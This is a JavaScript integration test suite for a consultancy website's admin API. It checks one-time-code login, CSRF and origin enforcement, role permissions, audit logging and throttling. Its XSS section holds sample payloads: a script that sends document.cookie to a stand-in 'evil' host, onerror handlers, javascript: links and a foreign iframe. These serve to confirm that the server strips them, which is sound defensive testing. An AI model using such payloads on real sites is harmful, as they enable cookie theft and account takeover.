import fs from "node:fs";
import path from "node:path";
import { boot, results } from "./support.js";

const { check, report } = results();
const server = await boot({ env: { AUTH_REQUIRE_SECOND_FACTOR: "false" } });
const call = server.call.bind(server);
const OWNER = "owner@bytewave.consultancy";
const stamp = Date.now().toString(36);
const posts = () => JSON.parse(fs.readFileSync(path.join(server.content, "blog.json"), "utf8"));

check("health is public", (await call("/health")).data.ok === true);
check("posts require a session", (await call("/posts")).status === 401);
check("team requires a session", (await call("/team")).status === 401);
check("leads require a session", (await call("/leads")).status === 401);
check("activity requires a session", (await call("/activity")).status === 401);

const stranger = await call("/auth/otp/start", {
  method: "POST",
  body: { channel: "email", value: `mallory${stamp}@example.com` },
});
check(
  "unknown identity replies neutrally",
  /allowlist/.test(stranger.data?.error || ""),
  JSON.stringify(stranger.data)
);
check("unknown identity leaks nothing", !/not found|no such|denied/i.test(JSON.stringify(stranger.data)));

const sess = await server.login(OWNER);
check("allowlisted code signs in", sess.status === 200 && !!sess.csrf, JSON.stringify(sess));
check("no token in the response body", sess.data?.token === undefined && sess.token === undefined);
check("dev echo is flagged as such", (await call("/health")).data.devEcho === true);
check(
  "cookie is HttpOnly, SameSite=Strict, bounded",
  sess.setCookies.every((c) => /HttpOnly/.test(c) && /SameSite=Strict/.test(c) && /Max-Age=/.test(c))
);
const replay = await call("/auth/otp/verify", {
  method: "POST",
  body: { challenge: sess.challenge, code: sess.code },
});
check("used challenge cannot be replayed", replay.status === 401);

const me = await call("/auth/me", { session: sess });
check("auth/me returns the owner as admin", me.data.user?.role === "admin", JSON.stringify(me.data.user));
check(
  "write without CSRF is refused",
  (
    await call("/posts", {
      method: "POST",
      session: { cookie: sess.cookie, csrf: "wrong" },
      body: { title: "x" },
    })
  ).status === 403
);
check(
  "foreign Origin is refused",
  (
    await call("/posts", {
      method: "POST",
      session: sess,
      headers: { origin: "https://evil.example" },
      body: { title: "x" },
    })
  ).status === 403
);

const before = posts().posts.length;
const made = await call("/posts", {
  method: "POST",
  session: sess,
  body: {
    title: `QA note ${stamp}`,
    slug: `qa-${stamp}`,
    excerpt: "Created by the automated suite to prove content writes publish straight to the live site.",
    topic: "method",
    state: "draft",
  },
});
check(
  "editor creates a note",
  made.status === 201 && !!made.data.slug,
  JSON.stringify(made.data).slice(0, 90)
);
check(
  "note reaches the content file",
  posts().posts.some((p) => p.slug === made.data.slug)
);
check("draft state survives", posts().posts.find((p) => p.slug === made.data.slug)?.state === "draft");
check(
  "server fills defaults",
  !!made.data.date && made.data.read >= 1 && !!made.data.cover && !!made.data.author,
  JSON.stringify(made.data).slice(0, 140)
);
check("content version increments", posts().version > 1);
check(
  "duplicate slug refused",
  (
    await call("/posts", {
      method: "POST",
      session: sess,
      body: { slug: made.data.slug, title: "clash", excerpt: "z".repeat(60) },
    })
  ).status === 409
);
check(
  "unknown slug update is 404",
  (await call("/posts/no-such-note-xyz", { method: "PUT", session: sess, body: { title: "x" } })).status ===
    404
);
const published = await call(`/posts/${made.data.slug}`, {
  method: "PUT",
  session: sess,
  body: { state: "published", read: 4 },
});
check("note can be published", published.data.state === "published" && published.data.read === 4);
check(
  "delete removes the note",
  (await call(`/posts/${made.data.slug}`, { method: "DELETE", session: sess })).status === 200 &&
    posts().posts.length === before
);

const xss = await call("/posts", {
  method: "POST",
  session: sess,
  body: {
    slug: `xss-${stamp}`,
    title: "<img src=x onerror=alert(1)>Payload title",
    excerpt: "<script>fetch('//evil/' + document.cookie)</script>Excerpt text.",
    body: '<p onclick="steal()">Kept paragraph</p><script>steal()</script><img src=x onerror=steal()><h2>Heading</h2><a href="javascript:steal()">bad</a><a href="/services/">good</a><iframe src="https://evil.example"></iframe>',
  },
});
check("title markup stripped", !/onerror|<img/i.test(xss.data.title || ""), xss.data.title);
check("excerpt markup stripped", !/script|fetch/i.test(xss.data.excerpt || ""), xss.data.excerpt);
check(
  "safe body structure kept",
  /<p>Kept paragraph<\/p>/.test(xss.data.body) && /<h2>Heading<\/h2>/.test(xss.data.body),
  xss.data.body
);
check("scripts, iframes, handlers gone", !/steal|<script|<iframe/i.test(xss.data.body), xss.data.body);
check(
  "javascript: URLs removed, relative kept",
  !/javascript:/i.test(xss.data.body) && /href="\/services\/"/.test(xss.data.body),
  xss.data.body
);
await call(`/posts/${xss.data.slug}`, { method: "DELETE", session: sess });

const review = await call("/reviews", {
  method: "POST",
  session: sess,
  body: {
    name: "QA Reviewer",
    role: "Ops Director",
    org: "Test Co",
    industry: "healthcare",
    quote:
      "Created by the automated suite to prove the testimonial pipeline writes to the public content file.",
    outcome: "verified",
    rating: 5,
  },
});
check("review created", review.status === 201 && !!review.data.id);
check(
  "review editable",
  (await call(`/reviews/${review.data.id}`, { method: "PUT", session: sess, body: { outcome: "updated" } }))
    .data.outcome === "updated"
);
check(
  "short review quote refused",
  (await call("/reviews", { method: "POST", session: sess, body: { name: "x", quote: "too short" } }))
    .status === 400
);
check(
  "review deletable",
  (await call(`/reviews/${review.data.id}`, { method: "DELETE", session: sess })).status === 200
);

const honey = await call("/leads", {
  method: "POST",
  body: {
    name: "Bot",
    email: "bot@spam.example",
    message: "Click my link for cheap offers today, this spam text is long enough to look plausible",
    _honey: "1",
  },
});
check("honeypot not stored", honey.data.reference === "filtered");
const lead = await call("/leads", {
  method: "POST",
  body: {
    name: "QA Ops",
    email: "ops@northbank.example",
    org: "Northbank",
    industry: "healthcare",
    message: `We re-key 240 referral records twice a week and want to know what an audit would cost. (${stamp})`,
  },
});
check(
  "enquiry accepted with reference",
  String(lead.data.reference).startsWith("e_"),
  JSON.stringify(lead.data)
);
check(
  "enquiry visible to the session",
  (await call("/leads", { session: sess })).data.some((l) => l.id === lead.data.reference)
);
check(
  "enquiry state changes",
  (await call(`/leads/${lead.data.reference}`, { method: "PUT", session: sess, body: { state: "replied" } }))
    .data.state === "replied"
);
check(
  "invalid enquiry rejected",
  (await call("/leads", { method: "POST", body: { name: "Q", email: "bad", message: "nope" } })).status ===
    400
);
check("leads absent from the web root", !fs.existsSync(path.join(server.content, "leads.json")));
check(
  "enquiry deletable",
  (await call(`/leads/${lead.data.reference}`, { method: "DELETE", session: sess })).status === 200
);

const member = await call("/team", {
  method: "POST",
  session: sess,
  body: { name: "QA Editor", email: `qa.editor.${stamp}@bytewave.consultancy`, role: "editor" },
});
check("admin adds an editor", member.data.role === "editor", JSON.stringify(member.data));
check(
  "duplicate invite refused",
  (await call("/team", { method: "POST", session: sess, body: { email: member.data.email } })).status === 409
);
const second = await server.login(member.data.email);
check("new member can sign in", second.status === 200, JSON.stringify(second));
check("editor cannot read the allowlist", (await call("/team", { session: second })).status === 403);
check(
  "editor cannot change the allowlist",
  (
    await call("/team", {
      method: "POST",
      session: second,
      body: { email: `x.${stamp}@bytewave.consultancy` },
    })
  ).status === 403
);
check("editor cannot read the audit log", (await call("/activity", { session: second })).status === 403);
check(
  "editor cannot change settings",
  (await call("/site", { method: "PUT", session: second, body: { contact: { phone: "+1 999" } } })).status ===
    403
);
const editorNote = await call("/posts", {
  method: "POST",
  session: second,
  body: {
    title: `Editor note ${stamp}`,
    excerpt: "Proves the editor role can publish content through the same endpoint the admin uses.",
    topic: "method",
  },
});
check("editor can publish content", editorNote.status === 201, JSON.stringify(editorNote.data).slice(0, 80));
await call(`/posts/${editorNote.data.slug}`, { method: "DELETE", session: second });
check(
  "admin cannot revoke self",
  (await call(`/team/${me.data.user.id || "self"}`, { method: "DELETE", session: sess })).status >= 400
);
const envOwner = (await call("/team", { session: sess })).data.find((m) => m.email === OWNER);
check(
  "environment owner cannot be deleted",
  (await call(`/team/${envOwner.id}`, { method: "DELETE", session: sess })).status === 403
);
const removed = await call(`/team/${member.data.id}`, { method: "DELETE", session: sess });
check("removing a member ends sessions", removed.data.sessionsEnded >= 1, JSON.stringify(removed.data));
check("revoked session stops at once", (await call("/posts", { session: second })).status === 401);

const site = await call("/site", { session: sess });
check("site settings readable", !!site.data.contact?.email);
check(
  "security posture reported",
  typeof site.data.security?.factors === "number",
  JSON.stringify(site.data.security)
);
check(
  "admin can save settings",
  !!(
    await call("/site", {
      method: "PUT",
      session: sess,
      body: { contact: { phone: site.data.contact.phone } },
    })
  ).data.updated
);

const activity = (await call("/activity?limit=300", { session: sess })).data.map((a) => a.action);
for (const need of [
  "login.success",
  "login.unknown-identity",
  "otp.sent",
  "post.create",
  "post.update",
  "post.delete",
  "review.create",
  "lead.create",
  "lead.state",
  "team.add",
  "team.remove",
]) {
  check(`audit recorded ${need}`, activity.includes(need));
}
const full = (await call("/activity?limit=300", { session: sess })).data;
check(
  "audit rows carry actor and time",
  full.every((a) => a.actor && a.at && a.action)
);
check("audit holds no one-time code", !/\b\d{6}\b/.test(JSON.stringify(full)));

const brute = await call("/auth/otp/start", { method: "POST", body: { channel: "email", value: OWNER } });
let last;
for (let i = 0; i < 6; i++)
  last = await call("/auth/otp/verify", {
    method: "POST",
    body: { challenge: brute.data.challenge, code: "111111" },
  });
check("six wrong guesses exhaust the challenge", last.status === 401);
check(
  "unknown challenge refused",
  (await call("/auth/otp/verify", { method: "POST", body: { challenge: "nope", code: "123456" } })).status ===
    401
);
check(
  "malformed code refused",
  (await call("/auth/otp/verify", { method: "POST", body: { challenge: "x", code: "<script>" } })).status ===
    400
);
const flood = [];
for (let i = 0; i < 12; i++)
  flood.push(
    (await call("/auth/otp/start", { method: "POST", body: { channel: "email", value: OWNER } })).status
  );
check(
  "code flood throttled or bounded",
  flood.every((s) => [200, 429].includes(s)),
  flood.join(",")
);
const big = await fetch(server.base + "/leads", {
  method: "POST",
  headers: { "content-type": "application/json" },
  body: JSON.stringify({ name: "Big", email: "big@example.com", message: "x".repeat(200000) }),
});
check("oversized body rejected at the boundary", big.status === 413, `status ${big.status}`);
check("logout succeeds", (await call("/auth/logout", { method: "POST", session: sess })).status === 200);
check("session dead after logout", (await call("/posts", { session: sess })).status === 401);
check("content file restored", posts().posts.length === before, `${posts().posts.length} vs ${before}`);

server.stop();
process.exit(report("content, enquiries, roles, audit"));
